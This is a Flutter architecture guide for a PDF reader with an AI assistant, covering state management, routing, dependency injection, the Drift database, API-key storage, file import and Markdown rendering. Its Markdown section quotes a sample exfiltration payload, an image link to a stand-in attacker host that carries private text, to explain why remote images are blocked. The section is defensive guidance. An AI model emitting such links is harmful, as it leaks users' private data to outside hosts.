# BLoC, go_router, Drift, DI, and File Lifecycle Guide

**Reviewed:** 2026-10-17. Code here is illustrative; the analyzer and current package docs decide. Versions: see `PACKAGE_VERSIONS.md`.

## 1. BLoC/Cubit — `flutter_bloc`, `bloc`

Docs: https://pub.dev/packages/flutter_bloc · https://pub.dev/packages/bloc · https://bloclibrary.dev

Use Cubit for straightforward transitions; use Bloc when event-driven concurrency (debounce/restart/drop) is justified. Don't create a Bloc to wrap a trivial property.

**Rules**
- Immutable states with explicit status (initial/loading/success/empty/failure). Prefer a `sealed` state hierarchy so the UI switch is exhaustive.
- Inject repositories/use cases through constructors; never create Dio/DB/OCR clients in widgets.
- `BlocBuilder` renders; `BlocListener` performs one-time effects (navigation, dialogs, snackbars). `BlocConsumer` only when both are needed.
- Use `buildWhen` / `BlocSelector` / `context.select` to limit rebuilds.
- `isClosed` check before every emit that follows an `await`.
- Cancel subscriptions/timers/outstanding requests in `close()`.
- Use operation IDs/`CancelToken` so stale results can't replace a newer selection.
- Never emit success when the repository call failed.

**Provider ownership (important)**
- `BlocProvider(create: ...)` **closes the Cubit automatically** when removed from the tree.
- `BlocProvider.value(value: ...)` does **not** close it; whoever created it must.
- Preferred for screens: `BlocProvider(create: (_) => getIt<PdfReaderCubit>()..loadDocument(bookId), child: ...)`, with the Cubit registered as a **factory**. Then the screen needs no manual `close()`.
- If you must create the Cubit in `State.initState` and use `.value`, close it in `dispose()` and keep it a factory.

```dart
sealed class PdfReaderState { const PdfReaderState(); }
final class PdfReaderInitial extends PdfReaderState { const PdfReaderInitial(); }
final class PdfReaderLoading extends PdfReaderState { const PdfReaderLoading(); }
final class PdfReaderError extends PdfReaderState { const PdfReaderError(this.failure); final AppFailure failure; }
final class PdfReaderLoaded extends PdfReaderState { /* book, progress, currentPage, totalPages, isFullScreen */ }
```

**pdfrx + BLoC:** create `PdfViewerController` and `PdfViewerParams` once, cache the `PdfViewer` per book, and wrap only the surrounding chrome in `BlocBuilder`/`BlocSelector`. Gate `onPageChanged` until `onViewerReady`. See `pdfrx-2.6.5-agent-guide.md` §9.

**Logging:** optionally set a `BlocObserver` that logs state **type names and transition metadata only**, never state payloads (they may contain book text or secrets).

Suggested Cubits/Blocs: Library, PdfReader, ProviderSettings, AiAssistant, ChatHistory, Bookmarks, Highlights. Add `bloc_concurrency` only if event transformers are needed.

## 2. Navigation — `go_router`

Docs: https://pub.dev/packages/go_router

Routes: `/library`, `/reader/:bookId`, `/bookmarks`, `/highlights`, `/history`, `/settings/providers`.

- Create the `GoRouter` **once** (not in `build`). Keep it in the composition root.
- Pass stable IDs, not entities, secrets, or raw PDF text. Optional page: `/reader/:bookId?page=12` (parse defensively).
- Load records through the screen's Cubit; handle missing/deleted IDs with a friendly "not found" state or redirect.
- Use `context.go` for location changes and `context.push`/`context.pop` for stack behavior; be consistent.
- Provide `errorBuilder`/`errorPageBuilder` for unknown routes.
- If Web is a target: test deep links and the browser back button.
- If the screen holds unsaved state (e.g. progress flush), flush in `dispose` or via `PopScope`.

## 3. Dependency injection — `get_it`

Docs: https://pub.dev/packages/get_it

- Long-lived singletons: database, repositories, Dio factory, secure key store, provider services (`registerLazySingleton`).
- Screen-scoped Cubits/Blocs: `registerFactory` (or `registerFactoryParam` for IDs).
- Never register a Cubit as a singleton and close it from a screen.
- Do all registrations in one `configureDependencies()` called from `main()` before `runApp`; `await` async singletons (DB open) there.
- Service-locator calls stay at the composition root/route builders; pass dependencies into constructors elsewhere.
- Tests: `getIt.reset()` in `setUp`/`tearDown` and register fakes.

## 4. Local database — `drift`, `drift_flutter`

Docs: https://pub.dev/packages/drift · https://pub.dev/packages/drift_flutter · https://pub.dev/packages/drift_dev

Tables: Books, ReadingProgress, Bookmarks, Highlights, Conversations, ChatMessages, AiProviderProfiles (metadata + secret **reference** only), AiModelProfiles, BookMemories, optional OcrPageCache.

- Foreign keys with `ON DELETE CASCADE` where a child can't outlive its parent (e.g. Bookmarks → Books).
- **Enable foreign keys explicitly** in `beforeOpen` (`PRAGMA foreign_keys = ON`); SQLite does not enforce them by default.
- Indexes for `(bookId, pageNumber)` and date-ordered queries.
- Transactions for multi-row writes (import, delete book + dependents).
- Bump `schemaVersion` and write `onUpgrade` steps for every schema change; use Drift's schema-dump/verification tooling for migration tests.
- Keep PDF bytes **out of the DB**: store a relative managed path + hash + metadata.
- Keep DB code out of widgets and Cubits; expose it through repositories.
- Tests: in-memory database; check CRUD, cascade, migration, and rollback.

```dart
@DriftDatabase(tables: [Books, ReadingProgress /* ... */])
class AppDatabase extends _$AppDatabase {
  AppDatabase([QueryExecutor? executor]) : super(executor ?? driftDatabase(name: 'reader_db'));
  @override int get schemaVersion => 1;
  @override MigrationStrategy get migration => MigrationStrategy(
        beforeOpen: (details) async => customStatement('PRAGMA foreign_keys = ON'),
      );
}
```
(Verify `driftDatabase(...)` options against the current `drift_flutter` README before use.)

Don't add `sqlite3_flutter_libs` by default (see `PACKAGE_VERSIONS.md`). Run `dart run build_runner build --delete-conflicting-outputs` only after annotated sources exist; inspect generated output.

## 5. API-key storage — `flutter_secure_storage`

Docs: https://pub.dev/packages/flutter_secure_storage

- Key name: `provider_api_key_<providerId>`. Support write/update/read/delete/rotate. Store secret custom headers the same way.
- Never put key values into ordinary models, DB rows, logs, `toString()`, or error messages. Models carry only `hasKey`/a reference.
- Create **one** `FlutterSecureStorage` instance behind a `SecretStore` interface so tests can fake it.
- Wrap reads/writes in try/catch; treat failures (e.g. keystore unavailable, undecryptable after restore) as a typed failure that asks the user to re-enter the key.
- v10 introduced custom Android ciphers and a minimum Android SDK of 23; v11 removed the old-data migration tool (upgrade via v10 if coming from older). Re-read the changelog on every major bump.
- Android Auto Backup can restore app files without the Keystore key; exclude secure-storage files from backup or handle decryption failure gracefully.
- iOS Keychain items can persist after uninstall; decide whether to clear on first run.
- Web works only on HTTPS/localhost and has a weaker threat model than native.

## 6. PDF import — `file_picker`, `path_provider`, `path`

Docs: https://pub.dev/packages/file_picker · https://pub.dev/packages/path_provider · https://pub.dev/packages/path

`file_picker` 12+ is a federated plugin; read the 13.x API docs and the per-platform setup instead of old tutorials.

Flow:
1. Pick with a PDF extension filter.
2. On mobile the returned path is usually a temporary copy; on Web there is no path (use bytes). Never persist the picker's path.
3. Copy into managed storage using a stream (avoid reading large files fully into memory), computing a SHA-256 as you go. Prefer `getApplicationSupportDirectory()` (private to the app) over the user-visible Documents directory.
4. Validate by opening with pdfrx and disposing; handle password-protected files.
5. Detect duplicates by hash; ask the user, don't silently overwrite.
6. Store `bookId`, display name, **relative** path, hash, size, page count. Resolve against the base directory at runtime (absolute iOS container paths change across launches/updates).
7. Delete the managed file only after confirming no row references it. Delete the copy if the DB insert fails.
8. Respect platform security-scoped access where relevant.

`PdfViewer.file` needs a real file-system path. A `content://` URI is not one. Use the managed copy (or `PdfViewer.data` on Web).

## 7. Preferences vs database

`shared_preferences`: small non-critical settings only (theme, last tab). Not chat history, bookmarks, highlights, relational data, or secrets. Drift: structured data. Secure storage: keys. Filesystem: PDF bytes.

## 8. Markdown and links — `flutter_markdown_plus`, `url_launcher`

Treat AI output as untrusted.
- Intercept link taps (`onTapLink`), show the full URL, allow only `https` (and optionally `mailto`), and open only after user confirmation.
- **Block remote images** in Markdown (supply an `imageBuilder` that returns an empty widget or a placeholder). A model could emit `![x](https://attacker/?q=<private text>)` to exfiltrate data when the image is fetched.
- Disable raw HTML if the widget supports it.
- The same confirm-before-open rule applies to links inside PDFs (pdfrx guide §7.6).

## 9. Commands

```bash
flutter pub get
dart run build_runner build --delete-conflicting-outputs
dart format .
flutter analyze
flutter test
```

Run code generation only after annotated sources exist, then inspect the generated output and rerun analysis/tests. Do not report unrun checks as passed.
